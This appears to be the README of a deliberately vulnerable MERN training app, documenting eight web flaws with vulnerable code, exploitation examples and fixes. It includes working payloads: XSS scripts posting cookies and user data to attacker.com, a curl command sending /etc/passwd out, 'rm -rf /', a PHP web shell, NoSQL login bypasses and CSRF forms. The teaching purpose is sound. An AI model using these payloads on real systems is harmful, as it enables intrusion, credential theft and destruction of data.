# Vulnerable MERN Stack Application - Vulnerability Documentation

⚠️ **WARNING: This application contains intentional security vulnerabilities for educational purposes only!**

## Table of Contents

1. [Overview](#overview)
2. [Vulnerability Categories](#vulnerability-categories)
3. [Detailed Vulnerability Analysis](#detailed-vulnerability-analysis)
4. [Exploitation Examples](#exploitation-examples)
5. [Recommended Fixes](#recommended-fixes)
6. [OWASP References](#owasp-references)

## Overview

This vulnerable web application is designed to demonstrate common security vulnerabilities found in web applications. It intentionally includes multiple security flaws to provide hands-on experience with penetration testing and security assessment.

**⚠️ IMPORTANT DISCLAIMERS:**
- This application is for educational purposes ONLY
- Never deploy to production or public networks
- Use only in isolated, controlled environments
- Dispose of test data after completion

## Vulnerability Categories

### 1. Injection Vulnerabilities
- **NoSQL Injection** in authentication
- **Command Injection** in ping functionality
- **Cross-Site Scripting (XSS)** in comments and search

### 2. Authentication & Session Management
- **Weak Session Management** with insecure cookies
- **No Authentication** on sensitive endpoints
- **Hardcoded Secrets** and weak JWT tokens

### 3. Access Control
- **Insecure Direct Object References (IDOR)**
- **Missing Authorization** checks
- **Client-side Only** protection

### 4. Security Misconfiguration
- **Insecure File Upload** without validation
- **Verbose Error Messages** with stack traces
- **Missing Security Headers**

### 5. Cross-Site Request Forgery (CSRF)
- **No CSRF Protection** on sensitive operations
- **State-changing Operations** without tokens

## Detailed Vulnerability Analysis

### 1. NoSQL Injection (A03:2021 - Injection)

**Location:** `/api/auth/login`

**Vulnerable Code:**
```javascript
const user = await User.findOne({
  username: username,
  password: password // Direct user input without sanitization
});
```

**Impact:** 
- Authentication bypass
- Data extraction
- Account takeover

**Exploitation:**
```javascript
// Login bypass payload
{
  "username": {"$ne": null},
  "password": {"$ne": null}
}

// Extract all users
{
  "username": {"$regex": ".*"},
  "password": {"$regex": ".*"}
}
```

### 2. Cross-Site Scripting (XSS) (A03:2021 - Injection)

**Location:** Comment system, search functionality

**Vulnerable Code:**
```javascript
// Server-side - no sanitization
const comment = new Comment({
  content: content, // Raw user input
  // ...
});

// Client-side - dangerous rendering
<div dangerouslySetInnerHTML={{ __html: comment.content }}></div>
```

**Impact:**
- Session hijacking
- Cookie theft
- Account takeover
- Malware distribution

**Exploitation:**
```html
<!-- Basic XSS -->
<script>alert('XSS')</script>

<!-- Cookie stealing -->
<script>document.location='http://attacker.com/steal?cookie='+document.cookie</script>

<!-- Session hijacking -->
<script>
fetch('/api/users', {credentials: 'include'})
.then(r => r.text())
.then(d => fetch('http://attacker.com/steal', {
  method: 'POST', 
  body: d
}))
</script>
```

### 3. Command Injection (A03:2021 - Injection)

**Location:** `/api/ping`

**Vulnerable Code:**
```javascript
const command = `ping -c 4 ${host}`;
exec(command, (error, stdout, stderr) => {
  // Direct command execution
});
```

**Impact:**
- Remote code execution
- System compromise
- Data exfiltration
- System destruction

**Exploitation:**
```bash
# Basic command injection
google.com; ls -la

# System information gathering
google.com && whoami
google.com && cat /etc/passwd

# Data exfiltration
google.com; curl http://attacker.com/steal -d @/etc/passwd

# System destruction (DON'T TRY!)
google.com && rm -rf /
```

### 4. Insecure File Upload (A01:2021 - Broken Access Control)

**Location:** `/api/upload`

**Vulnerable Code:**
```javascript
const upload = multer({
  storage: storage,
  fileFilter: function (req, file, cb) {
    cb(null, true); // Accept all file types
  }
});
```

**Impact:**
- Remote code execution
- Server compromise
- Malware distribution
- Storage exhaustion

**Exploitation:**
```php
<?php
// malicious.php
system($_GET['cmd']);
?>
```

### 5. Insecure Direct Object References (IDOR) (A01:2021 - Broken Access Control)

**Location:** `/api/users/:id`

**Vulnerable Code:**
```javascript
router.get('/:id', async (req, res) => {
  // No authentication check
  // No authorization check
  const user = await User.findById(id);
  res.json(user); // Returns all user data
});
```

**Impact:**
- Unauthorized data access
- Privacy violation
- Data modification
- Account takeover

**Exploitation:**
```bash
# Access any user profile
GET /api/users/507f1f77bcf86cd799439011

# Sequential ID enumeration
GET /api/users/1
GET /api/users/2
GET /api/users/3
```

### 6. Cross-Site Request Forgery (CSRF) (A01:2021 - Broken Access Control)

**Location:** All state-changing operations

**Vulnerable Code:**
```javascript
// No CSRF token validation
router.post('/', async (req, res) => {
  // Direct processing without CSRF protection
});
```

**Impact:**
- Unauthorized actions
- Data modification
- Account takeover
- Privilege escalation

**Exploitation:**
```html
<!-- CSRF attack form -->
<form action="http://vulnerable-app.com/api/users/123" method="POST">
  <input type="hidden" name="role" value="admin">
  <input type="submit" value="Click me">
</form>

<script>
// Automatic CSRF attack
fetch('/api/users/123', {
  method: 'PUT',
  body: JSON.stringify({role: 'admin'}),
  headers: {'Content-Type': 'application/json'}
});
</script>
```

### 7. Weak Session Management (A07:2021 - Identification and Authentication Failures)

**Location:** Session configuration

**Vulnerable Code:**
```javascript
app.use(session({
  secret: 'weaksecret123', // Weak secret
  cookie: {
    httpOnly: false, // XSS accessible
    secure: false,   // HTTP transmission
    maxAge: 24 * 60 * 60 * 1000 * 30 // Too long
  }
}));
```

**Impact:**
- Session hijacking
- Session fixation
- Cookie theft
- Account takeover

### 8. Information Disclosure (A09:2021 - Security Logging and Monitoring Failures)

**Location:** Error handling

**Vulnerable Code:**
```javascript
app.use((err, req, res, next) => {
  res.status(500).json({
    error: 'Internal Server Error',
    message: err.message,
    stack: err.stack, // Exposes stack trace
    details: err      // Exposes full error details
  });
});
```

**Impact:**
- System information disclosure
- Attack surface expansion
- Debugging information leakage

## Exploitation Examples

### Complete Attack Scenario

1. **Reconnaissance**
   ```bash
   # Discover endpoints
   curl http://localhost:5000/api/users
   curl http://localhost:5000/api/admin/dashboard
   ```

2. **Authentication Bypass**
   ```javascript
   // NoSQL injection to bypass login
   fetch('/api/auth/login', {
     method: 'POST',
     headers: {'Content-Type': 'application/json'},
     body: JSON.stringify({
       username: {"$ne": null},
       password: {"$ne": null}
     })
   });
   ```

3. **Privilege Escalation**
   ```javascript
   // CSRF to promote to admin
   fetch('/api/admin/users/USER_ID/role', {
     method: 'PUT',
     headers: {'Content-Type': 'application/json'},
     body: JSON.stringify({role: 'admin'})
   });
   ```

4. **Data Exfiltration**
   ```javascript
   // XSS payload for data theft
   <script>
   fetch('/api/users', {credentials: 'include'})
   .then(r => r.json())
   .then(data => fetch('http://attacker.com/steal', {
     method: 'POST',
     body: JSON.stringify(data)
   }));
   </script>
   ```

## Recommended Fixes

### 1. NoSQL Injection Prevention
```javascript
// Use parameterized queries
const user = await User.findOne({
  username: { $eq: username },
  password: { $eq: hashedPassword }
});

// Input validation
const { error, value } = Joi.object({
  username: Joi.string().alphanum().min(3).max(30).required(),
  password: Joi.string().min(8).required()
}).validate(req.body);
```

### 2. XSS Prevention
```javascript
// Server-side sanitization
const sanitizedContent = DOMPurify.sanitize(content);

// Client-side safe rendering
<div>{comment.content}</div> // Instead of dangerouslySetInnerHTML
```

### 3. Command Injection Prevention
```javascript
// Input validation and sanitization
const isValidHost = /^[a-zA-Z0-9.-]+$/.test(host);
if (!isValidHost) {
  return res.status(400).json({ error: 'Invalid host' });
}

// Use safe alternatives
const { spawn } = require('child_process');
const ping = spawn('ping', ['-c', '4', host]);
```

### 4. File Upload Security
```javascript
const upload = multer({
  storage: storage,
  limits: { fileSize: 5 * 1024 * 1024 }, // 5MB limit
  fileFilter: (req, file, cb) => {
    const allowedTypes = ['image/jpeg', 'image/png', 'image/gif'];
    if (allowedTypes.includes(file.mimetype)) {
      cb(null, true);
    } else {
      cb(new Error('Invalid file type'), false);
    }
  }
});
```

### 5. IDOR Prevention
```javascript
// Authentication middleware
const authenticate = (req, res, next) => {
  const token = req.headers.authorization;
  if (!token) return res.status(401).json({ error: 'Unauthorized' });
  // Verify token and set req.user
  next();
};

// Authorization check
if (req.user.id !== req.params.id && req.user.role !== 'admin') {
  return res.status(403).json({ error: 'Forbidden' });
}
```

### 6. CSRF Protection
```javascript
const csrf = require('csurf');
app.use(csrf());

// Include CSRF token in forms
app.get('/form', (req, res) => {
  res.render('form', { csrfToken: req.csrfToken() });
});
```

### 7. Secure Session Management
```javascript
app.use(session({
  secret: process.env.SESSION_SECRET, // Strong secret
  resave: false,
  saveUninitialized: false,
  cookie: {
    httpOnly: true,  // Prevent XSS access
    secure: true,   // HTTPS only
    maxAge: 1800000 // 30 minutes
  }
}));
```

### 8. Error Handling
```javascript
app.use((err, req, res, next) => {
  console.error(err); // Log to secure location
  res.status(500).json({
    error: 'Internal Server Error'
    // No stack trace or sensitive details
  });
});
```

## OWASP References

- [OWASP Top 10 - 2021](https://owasp.org/www-project-top-ten/)
- [OWASP Testing Guide](https://owasp.org/www-project-web-security-testing-guide/)
- [OWASP Cheat Sheet Series](https://cheatsheetseries.owasp.org/)
- [OWASP Application Security Verification Standard](https://owasp.org/www-project-application-security-verification-standard/)

### OWASP Top 10 Mapping

| Vulnerability | OWASP Category | Risk Level |
|---------------|----------------|------------|
| NoSQL Injection | A03:2021 - Injection | High |
| XSS | A03:2021 - Injection | High |
| Command Injection | A03:2021 - Injection | Critical |
| Insecure File Upload | A01:2021 - Broken Access Control | High |
| IDOR | A01:2021 - Broken Access Control | High |
| CSRF | A01:2021 - Broken Access Control | Medium |
| Weak Session Management | A07:2021 - Identification and Authentication Failures | High |
| Information Disclosure | A09:2021 - Security Logging and Monitoring Failures | Medium |

## Responsible Disclosure

When testing this application:

1. **Use only in isolated environments**
2. **Do not test against production systems**
3. **Respect privacy and legal boundaries**
4. **Report findings responsibly**
5. **Dispose of test data after completion**

## Additional Resources

- [PortSwigger Web Security Academy](https://portswigger.net/web-security)
- [OWASP ZAP](https://owasp.org/www-project-zap/)
- [Burp Suite](https://portswigger.net/burp)
- [Nmap](https://nmap.org/)
- [Metasploit](https://www.metasploit.com/)

---

**Remember: This application is for educational purposes only. Always practice responsible disclosure and ethical hacking principles.**
